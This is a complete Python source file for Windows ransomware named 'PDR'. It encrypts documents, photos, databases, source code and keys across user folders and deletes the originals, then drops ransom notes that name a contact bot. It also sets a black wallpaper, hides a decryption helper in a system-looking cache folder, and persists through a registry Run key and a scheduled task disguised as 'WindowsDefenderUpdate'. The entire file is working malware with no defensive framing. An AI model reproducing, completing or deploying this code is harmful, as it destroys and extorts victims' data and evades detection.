import os
import sys
import ctypes
import winreg
import shutil
import threading
import subprocess
import time
from pathlib import Path
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
from Crypto.Protocol.KDF import PBKDF2

EXT = ".pdr"
NOTE = "READ_ME_PDR.txt"
DESKTOP_WALL = "pdr_wallpaper.bmp"
OLD_WALL_FILE = Path(os.getenv("TEMP", "C:\\")) / "pdr_old_wall.txt"

MAX_FILE_SIZE = 1024 * 1024 * 1024
MIN_FILE_SIZE = 64
CREATE_NO_WINDOW = 0x08000000

def _user_dirs() -> list[Path]:
    out = []
    home = Path.home()
    for name in ("Desktop", "Documents", "Downloads", "Pictures",
                 "Music", "Videos", "OneDrive", "Favorites", "Contacts",
                 "Рабочий стол", "Документы", "Загрузки", "Изображения",
                 "Музыка", "Видео"):
        p = home / name
        if p.exists():
            out.append(p)
    appdata = os.getenv("APPDATA")
    if appdata:
        out.append(Path(appdata))
    return out

TARGET_EXTS = {
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt",
    ".rtf", ".odt", ".ods", ".odp", ".csv", ".epub",
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tiff", ".raw", ".heic",
    ".mp3", ".wav", ".flac", ".aac", ".ogg",
    ".mp4", ".avi", ".mkv", ".mov", ".wmv", ".flv",
    ".zip", ".rar", ".7z", ".tar", ".gz", ".bz2", ".xz",
    ".db", ".sqlite", ".sql", ".mdb", ".accdb",
    ".py", ".js", ".ts", ".java", ".cs", ".cpp", ".h", ".hpp", ".php",
    ".rb", ".go", ".rs", ".swift", ".kt", ".json", ".yaml", ".yml",
    ".xml", ".ini", ".cfg", ".toml", ".env",
    ".key", ".pem", ".crt", ".pfx", ".p12", ".asc", ".gpg",
    ".psd", ".ai", ".svg", ".fig", ".xd", ".sketch",
    ".exe", ".dll", ".msi", ".bat", ".cmd", ".ps1", ".vbs",
}

_EXCLUDE_NAMES = {
    "pdr.exe", "decrypt.exe", "winlogon.exe", "explorer.exe",
    "HWID.txt", "READ_ME_PDR.txt", "wissUnlock.cmd",
    "ntdll.dll", "kernel32.dll", "user32.dll", "advapi32.dll",
    "svchost.exe", "lsass.exe", "csrss.exe", "smss.exe", "wininit.exe",
    "services.exe", "fontdrvhost.exe", "dwm.exe",
}

_EXCLUDE_DIRS = {
    "windows", "winsxs", "system32", "syswow64",
    "program files", "program files (x86)", "programdata",
    "temp", "tmp", "caches", "themes", "cache", "gpucache", "code cache",
    "logs", "crashpad", "shadercache",
}

def _is_excluded(path: Path) -> bool:
    try:
        p = path.resolve()
    except Exception:
        return False
    name = p.name.lower()
    if name in _EXCLUDE_NAMES:
        return True
    parts = {x.lower() for x in p.parts}
    if parts & _EXCLUDE_DIRS:
        return True
    try:
        work = Path(os.getenv("TEMP", "C:\\"))
        master_dir = Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "Windows" / "Themes" / "Caches"
        for ex in (work, master_dir):
            try:
                if p.is_relative_to(ex):
                    return True
            except Exception:
                pass
    except Exception:
        pass
    return False

def _derive(key: bytes, salt: bytes) -> bytes:
    return PBKDF2(key, salt, dkLen=32, count=100_000)

def _encrypt_file(path: Path, master: bytes) -> bool:
    try:
        if path.suffix.lower() == EXT:
            return False
        if path.suffix.lower() not in TARGET_EXTS:
            return False
        if _is_excluded(path):
            return False
        try:
            st = path.stat()
        except OSError:
            return False
        if st.st_size < MIN_FILE_SIZE or st.st_size > MAX_FILE_SIZE:
            return False

        plaintext = path.read_bytes()
        salt = get_random_bytes(16)
        key = _derive(master, salt)
        nonce = get_random_bytes(12)
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        ct, tag = cipher.encrypt_and_digest(plaintext)

        blob = b"PDR1" + salt + nonce + tag + ct
        enc_path = path.with_suffix(path.suffix + EXT)
        enc_path.write_bytes(blob)
        path.unlink()
        return True
    except (PermissionError, OSError, MemoryError):
        return False
    except Exception:
        return False

def _decrypt_file(path: Path, master: bytes) -> bool:
    try:
        if path.suffix.lower() != EXT:
            return False
        blob = path.read_bytes()
        if blob[:4] != b"PDR1":
            return False
        salt, nonce, tag, ct = blob[4:20], blob[20:32], blob[32:48], blob[48:]
        key = _derive(master, salt)
        plain = AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
        orig = path.with_suffix("")
        orig.write_bytes(plain)
        path.unlink()
        return True
    except Exception:
        return False

def _save_old_wallpaper():
    try:
        buf = ctypes.create_unicode_buffer(512)
        ctypes.windll.user32.SystemParametersInfoW(0x0073, 512, buf, 0)
        if buf.value:
            OLD_WALL_FILE.write_text(buf.value, encoding="utf-8")
    except Exception:
        pass

def _wallpaper():
    try:
        _save_old_wallpaper()
        w, h = 1920, 1080
        row = b"\x00" * (w * 3)
        pad = (4 - (w * 3) % 4) % 4
        pixels = (row + b"\x00" * pad) * h
        header = b"BM" + (54 + len(pixels)).to_bytes(4, "little") + b"\x00" * 4
        header += (54).to_bytes(4, "little")
        header += (40).to_bytes(4, "little")
        header += w.to_bytes(4, "little", signed=True)
        header += h.to_bytes(4, "little", signed=True)
        header += (1).to_bytes(2, "little")
        header += (24).to_bytes(2, "little")
        header += b"\x00" * 24
        bmp = header + pixels
        out = Path(os.getenv("TEMP", "C:\\")) / DESKTOP_WALL
        out.write_bytes(bmp)
        ctypes.windll.user32.SystemParametersInfoW(20, 0, str(out), 3)
    except Exception:
        pass

def _lock_screen_block():
    pass

def _is_admin() -> bool:
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

def _install_decrypt_helper() -> Path | None:
    try:
        if getattr(sys, "frozen", False):
            src_dir = Path(sys.executable).resolve().parent
            candidates = [src_dir / "decrypt.exe"]
            if hasattr(sys, "_MEIPASS"):
                candidates.insert(0, Path(sys._MEIPASS) / "decrypt.exe")
        else:
            candidates = [Path(__file__).resolve().parent.parent / "decrypt.exe"]

        src = None
        for c in candidates:
            if c.exists():
                src = c
                break
        if src is None:
            return None

        dst_dir = Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "Windows" / "Themes" / "Caches"
        dst_dir.mkdir(parents=True, exist_ok=True)
        dst = dst_dir / "decrypt.exe"
        shutil.copy2(src, dst)
        ctypes.windll.kernel32.SetFileAttributesW(str(dst), 0x02 | 0x04)
        return dst
    except Exception:
        return None

def _install_wissunlock(work_dir: Path) -> Path | None:
    WISS_PASSWORD = "6857474"
    decrypt_path = Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "Windows" / "Themes" / "Caches" / "decrypt.exe"

    cmd_content = f"""@echo off
chcp 65001 >nul
setlocal

title wissUnlock
color 0A

echo.
echo  ========================================
echo    wissUnlock — File Recovery Tool
echo  ========================================
echo.

set "DECRYPT={decrypt_path}"

if not exist "%DECRYPT%" (
    echo  [ERROR] decrypt.exe not found at:
    echo  %DECRYPT%
    echo.
    echo  Cannot recover files. Contact support.
    pause
    exit /b 1
)

set /p PASS=  Enter password: 

if not "%PASS%"=="{WISS_PASSWORD}" (
    echo.
    echo  [ERROR] Wrong password.
    echo.
    pause
    exit /b 1
)

echo.
echo  [OK] Password correct. Decrypting files...
echo.

"%DECRYPT%" --from-master

if errorlevel 1 (
    echo.
    echo  [ERROR] Decryption failed.
    pause
    exit /b 1
)

echo.
echo  [OK] All files decrypted.
echo.
pause
exit /b 0
"""

    targets = []
    if _is_admin():
        targets.append(Path(os.getenv("WINDIR", "C:\\Windows")) / "System32" / "wissUnlock.cmd")
    targets += [
        Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "WindowsApps" / "wissUnlock.cmd",
        Path(os.getenv("APPDATA", str(Path.home()))) / "wissUnlock.cmd",
        work_dir / "wissUnlock.cmd",
    ]

    for target in targets:
        try:
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(cmd_content, encoding="utf-8")
            if "System32" not in str(target):
                try:
                    ctypes.windll.kernel32.SetFileAttributesW(str(target), 0x02 | 0x04)
                except Exception:
                    pass
            return target
        except (PermissionError, OSError):
            continue
    return None

def _note(path: Path, hwid: str, bot: str, password: str):
    text = (
        "=========================================\n"
        "  YOUR FILES ARE ENCRYPTED — PDR\n"
        "=========================================\n\n"
        f"HWID: {hwid}\n\n"
        "All your documents, photos and databases\n"
        "have been encrypted with AES-256-GCM.\n\n"
        "TO DECRYPT (3 ways):\n"
        "1. CMD (admin) → wissUnlock → password 6857474\n"
        "2. Open HWID.txt, send HWID to bot, run .bat\n"
        "3. decrypt.exe --from-master\n\n"
        f"Bot: @{bot}\n\n"
        "Do not modify .pdr files.\n"
    )
    (path / NOTE).write_text(text, encoding="utf-8")

def _persist(script_path: Path):
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                            r"Software\Microsoft\Windows\CurrentVersion\Run",
                            0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, "WindowsDefenderUpdate", 0, winreg.REG_SZ, str(script_path))
    except Exception:
        pass
    try:
        task = f'schtasks /Create /TN "WindowsDefenderUpdate" /TR "\"{script_path}\"" /SC ONLOGON /RL HIGHEST /F'
        subprocess.run(task, shell=True, capture_output=True, timeout=10,
                       creationflags=CREATE_NO_WINDOW)
    except Exception:
        pass

def _self_script() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable)
    return Path(sys.argv[0]).resolve()

def run(master_key: bytes, hwid: str, bot_username: str, work_dir: Path,
        password: str = "", lock_screen: bool = True, wallpaper: bool = True) -> dict:
    stats = {"encrypted": 0, "notes": 0, "errors": 0, "skipped": 0, "helper": None, "wissunlock": None}

    helper = _install_decrypt_helper()
    stats["helper"] = str(helper) if helper else None

    wiss = _install_wissunlock(work_dir)
    stats["wissunlock"] = str(wiss) if wiss else None

    for root in _user_dirs():
        if not root.exists():
            continue
        try:
            for path in root.rglob("*"):
                if not path.is_file():
                    continue
                if _encrypt_file(path, master_key):
                    stats["encrypted"] += 1
                else:
                    stats["skipped"] += 1
        except Exception:
            stats["errors"] += 1
        try:
            _note(root, hwid, bot_username, password)
            stats["notes"] += 1
        except Exception:
            pass

    _persist(_self_script())

    if wallpaper:
        _wallpaper()

    if lock_screen:
        try:
            from modules import winlock_gui
            threading.Thread(target=winlock_gui.run, daemon=False).start()
        except Exception:
            pass

    return stats

def decrypt_all(master_key: bytes) -> int:
    count = 0
    for root in _user_dirs():
        if not root.exists():
            continue
        for path in root.rglob(f"*{EXT}"):
            if _decrypt_file(path, master_key):
                count += 1
    return count
